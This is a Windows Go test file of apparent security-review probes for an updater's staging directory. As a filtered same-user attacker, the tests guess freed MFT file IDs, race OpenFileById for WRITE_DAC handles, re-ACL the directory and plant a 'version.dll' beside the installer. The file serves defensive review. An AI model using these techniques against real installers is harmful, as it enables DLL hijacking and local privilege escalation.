//go:build windows

package updater

import (
	"bytes"
	"os"
	"path/filepath"
	"sync"
	"sync/atomic"
	"syscall"
	"testing"
	"time"
	"unsafe"
)

// Review probes for #108 at 6c62f1c.

var (
	rvOpenFileByID    = syscall.NewLazyDLL("kernel32.dll").NewProc("OpenFileById")
	rvGetFinalPath    = syscall.NewLazyDLL("kernel32.dll").NewProc("GetFinalPathNameByHandleW")
	rvSetKernelObjSec = syscall.NewLazyDLL("advapi32.dll").NewProc("SetKernelObjectSecurity")
)

type rvFileIDDesc struct {
	Size uint32
	Type int32
	ID   int64
	_    int64
}

func rvFileID(h syscall.Handle) (uint64, error) {
	var fi syscall.ByHandleFileInformation
	if err := syscall.GetFileInformationByHandle(h, &fi); err != nil {
		return 0, err
	}
	return uint64(fi.FileIndexHigh)<<32 | uint64(fi.FileIndexLow), nil
}

func rvOpenByID(vol syscall.Handle, id uint64, access uint32) (syscall.Handle, error) {
	d := rvFileIDDesc{Size: 24, Type: 0, ID: int64(id)}
	share := uint32(syscall.FILE_SHARE_READ | syscall.FILE_SHARE_WRITE | syscall.FILE_SHARE_DELETE)
	r, _, e := rvOpenFileByID.Call(uintptr(vol), uintptr(unsafe.Pointer(&d)), uintptr(access), uintptr(share), 0, syscall.FILE_FLAG_BACKUP_SEMANTICS)
	if syscall.Handle(r) == syscall.InvalidHandle {
		return 0, e
	}
	return syscall.Handle(r), nil
}

func rvFinalPath(h syscall.Handle) string {
	buf := make([]uint16, 1024)
	n, _, _ := rvGetFinalPath.Call(uintptr(h), uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)), 0)
	return syscall.UTF16ToString(buf[:n])
}

// Claim check: can a directory created through NtCreateFile with an OWNER RIGHTS entry
// (no WRITE_DAC for anyone) still be re-ACLed through its creation handle? And the
// alternative: create with the owner's implicit WRITE_DAC, immediately drop it with an
// OW entry through the creation handle, and lock later through that same handle.
func TestReview108bWriteDACAtCreation(t *testing.T) {
	user, _ := currentUserSID()
	tok := filteredUserToken(t)
	locked, freeL, _ := securityDescriptor(lockedDirSDDL(user))
	defer freeL()
	owSD, freeOW, _ := securityDescriptor("D:P(A;;" + userDirRights + ";;;" + user + ")(A;;" + userDirRights + ";;;OW)(A;;FRFX;;;SY)(A;;FRFX;;;BA)")
	defer freeOW()
	plain, freeP, _ := securityDescriptor(stagingDirSDDL(user))
	defer freeP()

	d1 := filepath.Join(t.TempDir(), "ow-at-create")
	h1, err := createDir(d1, owSD, stagingDirAccess)
	t.Logf("A) create with OW, request WRITE_DAC: err=%v", err)
	if err == nil {
		r, _, e := rvSetKernelObjSec.Call(uintptr(h1), daclSecurityInformation|protectedDACLSecurityInformation, locked)
		t.Logf("A) re-ACL through creation handle: ok=%v (%v)", r != 0, e)
		syscall.CloseHandle(h1)
	}

	d2 := filepath.Join(t.TempDir(), "drop-then-lock")
	h2, err := createDir(d2, plain, stagingDirAccess)
	if err != nil {
		t.Fatal(err)
	}
	defer syscall.CloseHandle(h2)
	r, _, e := rvSetKernelObjSec.Call(uintptr(h2), daclSecurityInformation|protectedDACLSecurityInformation, owSD)
	t.Logf("B) drop owner WRITE_DAC through creation handle: ok=%v (%v)", r != 0, e)
	asFilteredUser(tok, func() {
		p, _ := syscall.UTF16PtrFromString(d2)
		h, err := syscall.CreateFile(p, 0x00040000|0x00020000, 7, nil, syscall.OPEN_EXISTING, syscall.FILE_FLAG_BACKUP_SEMANTICS, 0)
		t.Logf("B) other same-user open with WRITE_DAC after drop: err=%v", err)
		if err == nil {
			syscall.CloseHandle(h)
		}
	})
	if err := os.WriteFile(filepath.Join(d2, "f"), []byte("x"), 0o600); err != nil {
		t.Logf("B) add file after drop: %v", err)
	}
	r, _, e = rvSetKernelObjSec.Call(uintptr(h2), daclSecurityInformation|protectedDACLSecurityInformation, locked)
	t.Logf("B) later lock through the same creation handle: ok=%v (%v)", r != 0, e)
	_ = os.Remove(filepath.Join(d2, "f"))
	t.Error("review probe: see log")
}

// A handle to the staging directory opened by file ID (no name, no listing needed)
// while it still carries the owner's implicit WRITE_DAC re-ACLs it after stage()
// locked and verified it, and plants a DLL beside the held installer.
func TestReview108bStagingDirByFileID(t *testing.T) {
	tmp := t.TempDir()
	t.Setenv("TMP", tmp)
	t.Setenv("TEMP", tmp)
	tok := filteredUserToken(t)
	pv, _ := syscall.UTF16PtrFromString(tmp)
	vol, err := syscall.CreateFile(pv, 0, 7, nil, syscall.OPEN_EXISTING, syscall.FILE_FLAG_BACKUP_SEMANTICS, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer syscall.CloseHandle(vol)

	// Attacker: free a pool of MFT records whose sequence numbers it knows.
	var candidates []uint64
	asFilteredUser(tok, func() {
		pool := filepath.Join(tmp, "pool")
		_ = os.Mkdir(pool, 0o700)
		var paths []string
		var ids []uint64
		for i := 0; i < 64; i++ {
			p := filepath.Join(pool, "f"+string(rune('a'+i%26))+string(rune('a'+i/26)))
			f, err := os.Create(p)
			if err != nil {
				continue
			}
			id, _ := rvFileID(syscall.Handle(f.Fd()))
			f.Close()
			paths, ids = append(paths, p), append(ids, id)
		}
		for i, p := range paths {
			_ = os.Remove(p)
			rec, seq := ids[i]&0xFFFFFFFFFFFF, ids[i]>>48
			for s := seq; s < seq+3; s++ {
				candidates = append(candidates, s<<48|rec)
			}
		}
	})
	t.Logf("attacker candidates: %d", len(candidates))

	var mu sync.Mutex
	got := map[uint64]syscall.Handle{}
	var stop atomic.Bool
	var wg sync.WaitGroup
	wg.Add(1)
	go func() {
		defer wg.Done()
		asFilteredUser(tok, func() {
			for !stop.Load() {
				for _, id := range candidates {
					mu.Lock()
					_, have := got[id]
					mu.Unlock()
					if have {
						continue
					}
					if h, err := rvOpenByID(vol, id, 0x00040000|0x00020000|0x00100000); err == nil {
						mu.Lock()
						got[id] = h
						mu.Unlock()
					}
				}
			}
		})
	}()
	time.Sleep(50 * time.Millisecond)

	data := append(append([]byte{}, exeBytes...), bytes.Repeat([]byte{0x5a}, 32<<20)...)
	_ = captureLaunch(t)
	var report []string
	shellExecute = func(file, _ string) error {
		stop.Store(true)
		wg.Wait()
		sd, free, _ := securityDescriptor("D:P(A;;FA;;;" + mustSID(t) + ")")
		defer free()
		stagingDir := filepath.Dir(file)
		mu.Lock()
		defer mu.Unlock()
		asFilteredUser(tok, func() {
			for _, h := range got {
				p := rvFinalPath(h)
				report = append(report, "attacker holds WRITE_DAC handle to "+p)
				if r, _, _ := rvSetKernelObjSec.Call(uintptr(h), daclSecurityInformation|protectedDACLSecurityInformation, sd); r != 0 {
					report = append(report, "  re-ACLed it")
				}
			}
			if os.WriteFile(filepath.Join(stagingDir, "version.dll"), []byte("MZ dll"), 0o600) == nil {
				report = append(report, "BYPASS: planted version.dll beside "+file+" after stage() locked and verified it")
			}
		})
		t.Cleanup(func() { _ = os.RemoveAll(stagingDir); _ = os.Remove(filepath.Dir(stagingDir)) })
		return nil
	}
	err = installWindows(data, UpdateInfo{Version: "2.0.0"}, WindowsConfig{}, true, nil)
	stop.Store(true)
	wg.Wait()
	for _, h := range got {
		syscall.CloseHandle(h)
	}
	t.Logf("installWindows err=%v; hits=%d", err, len(got))
	for _, l := range report {
		t.Log(l)
	}
	for _, l := range report {
		if bytes.HasPrefix([]byte(l), []byte("BYPASS")) {
			t.Error(l)
		}
	}
	t.Error("review probe: see log")
}

func mustSID(t *testing.T) string {
	s, err := currentUserSID()
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// Diagnostic: given the staging dir's file ID, can a filtered same-user token open it
// by ID with WRITE_DAC while it is unlocked (no name, outer not listable)? And how do
// the IDs of a fresh outer/staging pair relate to records the attacker just freed?
func TestReview108bOpenByIDDiag(t *testing.T) {
	tmp := t.TempDir()
	tok := filteredUserToken(t)
	user := mustSID(t)
	outerSD, f1, _ := securityDescriptor(outerDirSDDL(user))
	defer f1()
	dirSD, f2, _ := securityDescriptor(stagingDirSDDL(user))
	defer f2()
	pv, _ := syscall.UTF16PtrFromString(tmp)
	vol, _ := syscall.CreateFile(pv, 0, 7, nil, syscall.OPEN_EXISTING, syscall.FILE_FLAG_BACKUP_SEMANTICS, 0)
	defer syscall.CloseHandle(vol)
	var freed []uint64
	asFilteredUser(tok, func() {
		for i := 0; i < 8; i++ {
			p := filepath.Join(tmp, "probe"+string(rune('a'+i)))
			f, err := os.Create(p)
			if err != nil {
				continue
			}
			id, _ := rvFileID(syscall.Handle(f.Fd()))
			f.Close()
			_ = os.Remove(p)
			freed = append(freed, id)
		}
	})
	outer := filepath.Join(tmp, "gouri-diag-outer")
	oh, err := createDir(outer, outerSD, fileTraverse|readControl|synchronize)
	if err != nil {
		t.Fatal(err)
	}
	defer syscall.CloseHandle(oh)
	dir := filepath.Join(outer, "0123456789abcdef0123456789abcdef")
	dh, err := createDir(dir, dirSD, stagingDirAccess)
	if err != nil {
		t.Fatal(err)
	}
	defer syscall.CloseHandle(dh)
	idOf := func(p string) uint64 {
		u, _ := syscall.UTF16PtrFromString(p)
		h, err := syscall.CreateFile(u, 0x80, 7, nil, syscall.OPEN_EXISTING, syscall.FILE_FLAG_BACKUP_SEMANTICS, 0)
		if err != nil {
			t.Logf("open %s for id: %v", p, err)
			return 0
		}
		defer syscall.CloseHandle(h)
		id, _ := rvFileID(h)
		return id
	}
	oid, did := idOf(outer), idOf(dir)
	for _, id := range freed {
		t.Logf("freed rec=%d seq=%d", id&0xFFFFFFFFFFFF, id>>48)
	}
	t.Logf("outer rec=%d seq=%d; staging rec=%d seq=%d", oid&0xFFFFFFFFFFFF, oid>>48, did&0xFFFFFFFFFFFF, did>>48)
	asFilteredUser(tok, func() {
		h, err := rvOpenByID(vol, did, 0x00040000|0x00020000|0x00100000)
		t.Logf("filtered user OpenFileById(staging, WRITE_DAC) err=%v", err)
		if err == nil {
			t.Logf("  name via handle: %s", rvFinalPath(h))
			syscall.CloseHandle(h)
		}
		h, err = rvOpenByID(vol, oid, 0x1)
		t.Logf("filtered user OpenFileById(outer, LIST) err=%v", err)
		if err == nil {
			syscall.CloseHandle(h)
		}
	})
	_ = syscall.CloseHandle(dh)
	_ = os.Remove(dir)
	t.Error("review probe: see log")
}

// Does a FILE_ADD_FILE handle opened before the lock (the drop-then-lock design still
// grants the user ADD_FILE until the lock) let a relative NtCreateFile add a child after it?
func TestReview108bAddFileHandleAfterLock(t *testing.T) {
	user := mustSID(t)
	tok := filteredUserToken(t)
	plain, f1, _ := securityDescriptor(stagingDirSDDL(user))
	defer f1()
	owSD, f2, _ := securityDescriptor("D:P(A;;" + userDirRights + ";;;" + user + ")(A;;" + userDirRights + ";;;OW)(A;;FRFX;;;SY)(A;;FRFX;;;BA)")
	defer f2()
	locked, f3, _ := securityDescriptor(lockedDirSDDL(user))
	defer f3()
	dir := filepath.Join(t.TempDir(), "addfile")
	h, err := createDir(dir, plain, stagingDirAccess)
	if err != nil {
		t.Fatal(err)
	}
	defer syscall.CloseHandle(h)
	rvSetKernelObjSec.Call(uintptr(h), daclSecurityInformation|protectedDACLSecurityInformation, owSD)
	var ah syscall.Handle
	asFilteredUser(tok, func() {
		p, _ := syscall.UTF16PtrFromString(dir)
		ah, err = syscall.CreateFile(p, 0x2|0x20|0x00100000, 7, nil, syscall.OPEN_EXISTING, syscall.FILE_FLAG_BACKUP_SEMANTICS, 0)
		t.Logf("pre-lock ADD_FILE open: err=%v", err)
	})
	r, _, _ := rvSetKernelObjSec.Call(uintptr(h), daclSecurityInformation|protectedDACLSecurityInformation, locked)
	t.Logf("lock ok=%v", r != 0)
	asFilteredUser(tok, func() {
		nt, _ := syscall.UTF16FromString("version.dll")
		name := unicodeString{Length: uint16(2 * (len(nt) - 1)), MaximumLength: uint16(2 * len(nt)), Buffer: &nt[0]}
		oa := objectAttributes{RootDirectory: ah, ObjectName: &name, Attributes: objCaseInsensitive}
		oa.Length = uint32(unsafe.Sizeof(oa))
		var fh syscall.Handle
		var iosb ioStatusBlock
		st, _, _ := procNtCreateFile.Call(uintptr(unsafe.Pointer(&fh)), syscall.GENERIC_WRITE|0x00100000, uintptr(unsafe.Pointer(&oa)), uintptr(unsafe.Pointer(&iosb)), 0, syscall.FILE_ATTRIBUTE_NORMAL, 0, fileCreate, fileSyncIONonAlert|0x40, 0, 0)
		t.Logf("relative create through pre-lock ADD_FILE handle after lock: status=%#x", st)
		if st == 0 {
			syscall.CloseHandle(fh)
		}
		werr := os.WriteFile(filepath.Join(dir, "by-path.dll"), []byte("x"), 0o600)
		t.Logf("create by path after lock: %v", werr)
	})
	if ah != 0 {
		syscall.CloseHandle(ah)
	}
	t.Error("review probe: see log")
}
